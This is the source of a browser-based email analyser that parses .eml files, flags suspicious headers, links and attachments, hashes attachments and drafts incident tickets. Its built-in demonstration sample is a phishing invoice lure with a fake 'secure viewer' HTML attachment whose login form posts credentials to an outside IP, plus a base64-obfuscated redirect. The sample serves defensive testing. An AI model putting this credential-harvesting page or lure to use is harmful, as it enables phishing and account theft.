import { attachmentFlags, flattenTree, MAX_EML, parseEml } from "../lib/eml.js";
import { inspectFile } from "../lib/fileinspect.js";
import { hashAll } from "../lib/hash.js";
import { inspectHtml } from "../lib/htmllinks.js";
import { htmlReportPanels, htmlTicket } from "../htmllinks-view.js";
import { $, copyButton, download, empty, errorBox, findingsList, h, iocActions, live, pill, ticketButton } from "../ui.js";

const root = document.body.dataset.root ?? "./";
const SEV = { high: 0, medium: 1, low: 2, info: 3 };
const MAX_BODY_CHARS = 200_000;

// ---------------------------------------------------------------- fictional sample (.example domains, documentation IPs)
const enc = new TextEncoder();
const b64 = (bytes) => btoa(Array.from(bytes, (b) => String.fromCharCode(b)).join(""));
const wrap = (s, n = 76) => s.match(new RegExp(`.{1,${n}}`, "g"))?.join("\n") ?? "";
const word = (text) => `=?UTF-8?B?${b64(enc.encode(text))}?=`;
function qp(text) {
  const out = [];
  for (const line of text.split("\n")) {
    let cur = "";
    for (const b of enc.encode(line)) {
      const piece = b === 0x3d || b > 0x7e || (b < 0x20 && b !== 0x09) ? `=${b.toString(16).toUpperCase().padStart(2, "0")}` : String.fromCharCode(b);
      if (cur.length + piece.length > 75) {
        out.push(`${cur}=`);
        cur = "";
      }
      cur += piece;
    }
    out.push(cur);
  }
  return out.join("\n");
}

const SAMPLE_TEXT = `Hello Jordan,

Our records show invoice 4471 (€ 18,240.00) is now 14 days overdue. We’ve attached the invoice and the remittance advice for your accounts team.

To avoid a late-payment fee, please confirm payment details at https://portal.halvorsen-supply.example/invoices/4471 before Friday.

The archive password is 4471.

Kind regards,
Marta Lindqvist
Accounts Receivable, Halvorsen Supply Co.`;

const SAMPLE_HTML = `<html><body style="font-family:Calibri,sans-serif">
<p>Hello Jordan,</p>
<p>Our records show invoice <b>4471</b> (&euro; 18,240.00) is now 14 days overdue. We&rsquo;ve attached the invoice and the remittance advice.</p>
<p>To avoid a late-payment fee, please confirm payment details before Friday:<br>
<a href="https://halvorsen-supply.example.invoice-portal-secure.example/4471/login?ref=j.ito%40brightwater.example">https://portal.halvorsen-supply.example/invoices/4471</a></p>
<p>Questions? <a href="https://brightwater.example@198.51.100.61/support">Contact our billing desk</a></p>
<div style="display:none">Quarterly newsletter: product updates and holiday opening hours.</div>
<p>Kind regards,<br>Marta Lindqvist<br>Accounts Receivable, Halvorsen Supply Co.</p>
</body></html>`;

const SAMPLE_ATTACHMENT = `<!DOCTYPE html>
<html><head><title>Invoice_4471.pdf - Secure Viewer</title></head>
<body>
<p>This document is protected. Sign in with your email account to view the invoice.</p>
<form action="https://203.0.113.77/inv/collect.php" method="post">
  <input type="email" name="login" value="j.ito@brightwater.example">
  <input type="password" name="pass">
  <button type="submit">View document</button>
</form>
<script>var r = atob("aHR0cHM6Ly9kb2NzLmJyaWdodHdhdGVyLmV4YW1wbGUv"); setTimeout(function () { window.location = r; }, 9000);</script>
</body></html>`;

const SAMPLE_ZIP =
  "UEsDBBQAAAAAAABIgV2yyBqwOQAAADkAAAAdAAAAUmVtaXR0YW5jZV9BZHZpY2VfNDQ3MS5wZGYuanMvLyBTT0NraXQgc2FtcGxlOiBoYXJtbGVzcyBwbGFjZWhvbGRlciwgbm90IHJlYWwgbWFsd2FyZQpQSwMEFAAAAAAAAEiBXfgI7ak0AAAANAAAAAoAAAByZWFkbWUudHh0T3BlbiB0aGUgcmVtaXR0YW5jZSBhZHZpY2UgdG8gdmlldyBwYXltZW50IGRldGFpbHMuClBLAQIUABQAAAAAAABIgV2yyBqwOQAAADkAAAAdAAAAAAAAAAAAAACAAQAAAABSZW1pdHRhbmNlX0FkdmljZV80NDcxLnBkZi5qc1BLAQIUABQAAAAAAABIgV34CO2pNAAAADQAAAAKAAAAAAAAAAAAAACAAXQAAAByZWFkbWUudHh0UEsFBgAAAAACAAIAgwAAANAAAAAAAA==";

function sampleEml() {
  return `Return-Path: <bounce-4471@mailer.bulk-send.example>
Received: from mailer.bulk-send.example (mailer.bulk-send.example [203.0.113.25])
	by mx1.brightwater.example with ESMTPS id 4Xk2pL0q9Zz1
	for <j.ito@brightwater.example>; Tue, 15 Dec 2026 09:41:07 +0000
Authentication-Results: mx1.brightwater.example;
	spf=softfail smtp.mailfrom=mailer.bulk-send.example;
	dkim=none; dmarc=fail header.from=halvorsen-supply.example
From: =?utf-8?Q?Halvorsen_Supply_=E2=80=93_Accounts?= <accounts@halvorsen-supply.example>
Reply-To: billing.desk@freemail-inbox.example
To: Jordan Ito <j.ito@brightwater.example>
Subject: ${word("Überfällige Zahlung – Invoice 4471 overdue")}
Date: Tue, 15 Dec 2026 09:40:58 +0000
Message-ID: <20261215094058.4471.b7c2@mailer.bulk-send.example>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="==MIX_4471=="

This is a multi-part message in MIME format.

--==MIX_4471==
Content-Type: multipart/alternative; boundary="--ALT_4471"

----ALT_4471
Content-Type: text/plain; charset="utf-8"
Content-Transfer-Encoding: quoted-printable

${qp(SAMPLE_TEXT)}

----ALT_4471
Content-Type: text/html; charset="utf-8"
Content-Transfer-Encoding: quoted-printable

${qp(SAMPLE_HTML)}

----ALT_4471--

--==MIX_4471==
Content-Type: application/octet-stream; name="Invoice_4471.pdf.html"
Content-Disposition: attachment; filename="Invoice_4471.pdf.html"
Content-Transfer-Encoding: base64

${wrap(b64(enc.encode(SAMPLE_ATTACHMENT)))}

--==MIX_4471==
Content-Type: application/zip
Content-Disposition: attachment;
	filename*=UTF-8''Remittance%20Advice%204471.zip
Content-Transfer-Encoding: base64

${wrap(SAMPLE_ZIP)}

--==MIX_4471==--
`;
}

// ---------------------------------------------------------------- rendering
const fmtSize = (n) => (n < 1024 ? `${n.toLocaleString()} bytes` : n < 1048576 ? `${(n / 1024).toFixed(1)} KB (${n.toLocaleString()} bytes)` : `${(n / 1048576).toFixed(2)} MB (${n.toLocaleString()} bytes)`);
const safeName = (name, i) => `${(name || `attachment-${i + 1}`).replace(/[\u0000-\u001f\u007f\u200b-\u200f\u202a-\u202e\u2066-\u2069\\/:*?"<>|]+/g, "_").slice(0, 150)}.bin`;
const addressOf = (v) => String(v).match(/[A-Z0-9._%+-]+@[A-Z0-9.-]+\.[A-Z]{2,}/gi)?.pop() ?? "";
const domainOf = (v) => (String(v).match(/@([a-z0-9.-]+)>?\s*$/i)?.[1] ?? "").toLowerCase();

function kv(rows) {
  return h("dl.kv", {}, rows.filter(Boolean).flatMap(([k, v, extra]) => [h("dt", {}, k), h("dd", {}, h("span.mono", {}, v), " ", copyButton(v), extra ?? null)]));
}

function headerPanel(r) {
  const order = ["From", "Reply-To", "Return-Path", "To", "Cc", "Subject", "Date", "Message-ID"];
  const rows = order.filter((k) => r.key[k]).map((k) => {
    const a = ["From", "Reply-To", "Return-Path"].includes(k) ? addressOf(r.key[k]) : "";
    return [k, r.key[k], a ? h("div", {}, iocActions(a, "email")) : null];
  });
  return h(
    "div.panel",
    {},
    h("h2", {}, "Key headers"),
    rows.length ? kv(rows) : empty("No standard headers found."),
    h(
      "div.toolbar",
      {},
      h("a", { href: `${root}tools/email-header-analyzer/` }, "Open the Email Header Analyzer"),
      h("span.hint", {}, " for the Received chain and SPF/DKIM/DMARC: paste the raw headers there."),
      h("span.spacer"),
      r.headerText ? copyButton(r.headerText, "Copy raw headers") : null,
    ),
  );
}

function messageFindings(r) {
  const out = [];
  const from = domainOf(r.key.From ?? "");
  const reply = domainOf(r.key["Reply-To"] ?? "");
  const ret = domainOf(r.key["Return-Path"] ?? "");
  if (from && reply && from !== reply) out.push({ severity: "medium", title: "Reply-To goes to a different domain than From", detail: `Replies go to ${reply}, not ${from}`, attack: "T1656" });
  if (from && ret && from !== ret && !ret.endsWith(`.${from}`)) out.push({ severity: "low", title: "Return-Path domain differs from From", detail: `${ret} vs ${from} (normal for mailing services, check SPF/DMARC)` });
  return out;
}

function treePanel(r) {
  const rows = flattenTree(r.root);
  return h(
    "div.panel",
    {},
    h("h2", {}, `MIME structure (${rows.length} part${rows.length === 1 ? "" : "s"})`),
    h(
      "div.table-wrap",
      {},
      h(
        "table.data",
        {},
        h("thead", {}, h("tr", {}, h("th", {}, "Part"), h("th", {}, "Content type"), h("th", {}, "Encoding"), h("th", {}, "Size"), h("th", {}, "Name / role"))),
        h(
          "tbody",
          {},
          rows.map((x) =>
            h(
              "tr",
              {},
              h("td.mono", {}, x.path),
              h("td.mono", {}, `${"\u00a0\u00a0".repeat(x.depth)}${x.depth ? "└ " : ""}${x.type}${x.charset ? `; ${x.charset}` : ""}`),
              h("td.mono", {}, x.type.startsWith("multipart/") ? "–" : x.encoding),
              h("td", {}, fmtSize(x.size)),
              h("td", {}, x.filename ? h("span.mono", {}, x.filename) : "", x.node.isAttachment ? [" ", pill("neutral", x.type.startsWith("message/") ? "attached email" : "attachment")] : x.node.text != null ? [" ", pill("info", "body")] : ""),
            ),
          ),
        ),
      ),
    ),
  );
}

function hashRows(hashes) {
  const types = { MD5: "md5", "SHA-1": "sha1", "SHA-256": "sha256" };
  return h(
    "dl.kv",
    {},
    Object.entries(types).flatMap(([k, t]) => [h("dt", {}, k), h("dd", {}, h("span.mono", {}, hashes[k]), " ", copyButton(hashes[k]), h("div", {}, iocActions(hashes[k], t)))]),
  );
}

function attachmentCard(a, i) {
  const flags = [...a.flags].sort((x, y) => SEV[x.severity] - SEV[y.severity]);
  return h(
    "div.panel",
    {},
    h(
      "div.toolbar.top",
      {},
      h("h2", {}, `${i + 1}. ${a.node.filename || "(no file name)"}`),
      a.worst !== "info" ? pill(a.worst, a.worst) : pill("ok", "no flags"),
      h("span.spacer"),
      h("button.small", { type: "button", onclick: () => download(safeName(a.node.filename, i), a.node.bytes, "application/octet-stream") }, "Save as .bin"),
    ),
    h(
      "dl.kv",
      {},
      [
        ["Declared type", a.node.type],
        ["Detected type", a.inspect.type],
        ["Size", fmtSize(a.node.size)],
        ["Disposition", a.node.disposition || "(none)"],
        ["Transfer encoding", a.node.encoding],
        ["MIME part", a.node.path || "root"],
        a.node.contentId ? ["Content-ID", a.node.contentId] : null,
      ]
        .filter(Boolean)
        .flatMap(([k, v]) => [h("dt", {}, k), h("dd", {}, h("span.mono", {}, v))]),
    ),
    findingsList(flags.map((f) => ({ severity: f.severity, title: f.message, attack: f.attack }))),
    a.zip ? h("div.stack", {}, h("h3", {}, `Inside the ZIP (${a.zip.length})`), h("pre.big-output.scroll", {}, a.zip.map((e) => `${e.encrypted ? "[encrypted] " : ""}${e.name}  (${e.size.toLocaleString()} bytes)`).join("\n"))) : null,
    h("h3", {}, "Hashes"),
    hashRows(a.hashes),
  );
}

function bodyPanels(r) {
  const out = [];
  r.bodies.forEach((b) => {
    const label = `Body part ${b.path || "root"} (${b.type})`;
    const text = b.text.length > MAX_BODY_CHARS ? `${b.text.slice(0, MAX_BODY_CHARS)}\n… (${(b.text.length - MAX_BODY_CHARS).toLocaleString()} more characters)` : b.text;
    if (b.type === "text/html") {
      const rep = inspectHtml(b.text);
      out.push(...htmlReportPanels(rep, `HTML body ${b.path || ""}`.trim()));
      out.push(h("div.panel", {}, h("details", {}, h("summary", {}, `Show HTML source of part ${b.path || "root"} as text`), h("pre.big-output.scroll", {}, text))));
    } else {
      out.push(h("div.panel", {}, h("div.toolbar.top", {}, h("h2", {}, label), h("span.spacer"), copyButton(b.text)), h("pre.big-output.scroll", {}, text || "(empty)")));
    }
  });
  return out;
}

let runId = 0;
let currentLabel = "";

async function show(input, label) {
  const id = ++runId;
  const r = parseEml(input);
  const attachments = await Promise.all(
    r.attachments.map(async (node) => {
      const inspect = inspectFile(node.bytes, node.filename);
      const extra = attachmentFlags(node.filename, node.type, node.bytes, inspect);
      const flags = [...inspect.flags.filter((f) => f.severity !== "info" || !extra.flags.length), ...extra.flags];
      const worst = flags.reduce((w, f) => (SEV[f.severity] < SEV[w] ? f.severity : w), "info");
      return { node, inspect, flags, zip: extra.zip, worst, hashes: await hashAll(node.bytes) };
    }),
  );
  if (id !== runId) return;

  const htmlFindings = r.bodies.filter((b) => b.type === "text/html").flatMap((b) => inspectHtml(b.text).findings.filter((f) => f.severity !== "info").map((f) => ({ ...f, title: `HTML body: ${f.title}` })));
  const all = [
    ...messageFindings(r),
    ...attachments.flatMap((a) => a.flags.filter((f) => f.severity !== "info").map((f) => ({ severity: f.severity, title: `${a.node.filename || "attachment"}: ${f.message}`, attack: f.attack }))),
    ...htmlFindings,
  ];
  const summary = [label, fmtSize(r.size), `${flattenTree(r.root).length} MIME parts`, `${attachments.length} attachment${attachments.length === 1 ? "" : "s"}`, `${r.bodies.length} body part${r.bodies.length === 1 ? "" : "s"}`];
  for (const s of ["high", "medium", "low"]) {
    const n = all.filter((f) => f.severity === s).length;
    if (n) summary.push(`${n} ${s}`);
  }

  $("#results").replaceChildren(...[
    h("div.toolbar.top", {}, h("p.hint", {}, summary.filter(Boolean).join(" · ")), h("span.spacer"), ticketButton(() => ticket(r, all, attachments))),
    r.warnings.length ? errorBox(r.warnings.join(" · ")) : null,
    headerPanel(r),
    h("div.panel", {}, h("h2", {}, "Findings"), all.length ? findingsList(all) : findingsList([{ severity: "info", title: "No risky attachments or links found", detail: "Still verify the sender with the header analyzer." }])),
    h("div.panel", {}, h("h2", {}, `Attachments (${attachments.length})`), attachments.length ? null : empty("No attachments in this message.")),
    ...attachments.map(attachmentCard),
    ...bodyPanels(r),
    treePanel(r),
  ].filter(Boolean));
}

function ticket(r, all, attachments) {
  const high = all.filter((f) => f.severity === "high").length;
  const medium = all.filter((f) => f.severity === "medium").length;
  const verdict = high ? "Likely malicious message" : medium ? "Suspicious message" : "No strong signals";
  const html = r.bodies.filter((b) => b.type === "text/html").map((b) => htmlTicket(inspectHtml(b.text)));
  const emails = ["From", "Reply-To", "Return-Path"].map((k) => addressOf(r.key[k] ?? "")).filter(Boolean);
  return {
    summary: `${verdict}: "${r.key.Subject || "(no subject)"}" from ${addressOf(r.key.From ?? "") || "unknown sender"}, ${attachments.length} attachment${attachments.length === 1 ? "" : "s"}`,
    findings: all,
    iocs: [
      ...emails.map((value) => ({ type: "email", value })),
      ...attachments.map((a) => ({ type: "sha256", value: a.hashes["SHA-256"] })),
      ...html.flatMap((t) => t.iocs),
    ],
    notes: attachments.map((a) => `Attachment: ${a.node.filename || "(no name)"} · ${a.inspect.type} · ${fmtSize(a.node.size)} · SHA-256 ${a.hashes["SHA-256"]}`).join("\n"),
  };
}

function fail(err) {
  $("#results").replaceChildren(errorBox(`Could not read the message: ${err.message}`));
}

$("#file").addEventListener("change", async () => {
  const file = $("#file").files[0];
  if (!file) return;
  if (file.size > MAX_EML) {
    $("#results").replaceChildren(errorBox(`Files over ${MAX_EML / 1048576} MB are too large for this tool.`));
    return;
  }
  $("#input").value = "";
  currentLabel = file.name;
  $("#results").replaceChildren(empty(`Reading ${file.name}…`));
  try {
    await show(new Uint8Array(await file.arrayBuffer()), file.name);
  } catch (err) {
    fail(err);
  }
});

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#file").value = "";
    $("#input").value = sampleEml();
    currentLabel = "Sample message";
    show($("#input").value, currentLabel).catch(fail);
  }),
);

live(
  [$("#input")],
  () => {
    const text = $("#input").value;
    if (!text.trim()) {
      if (!$("#file").files.length) $("#results").replaceChildren(empty("Choose an .eml file, paste a raw message, or load the sample."));
      return;
    }
    $("#file").value = "";
    show(text, currentLabel === "Sample message" ? currentLabel : "Pasted message").catch(fail);
  },
  250,
);
$("#input").addEventListener("input", () => {
  currentLabel = "";
});
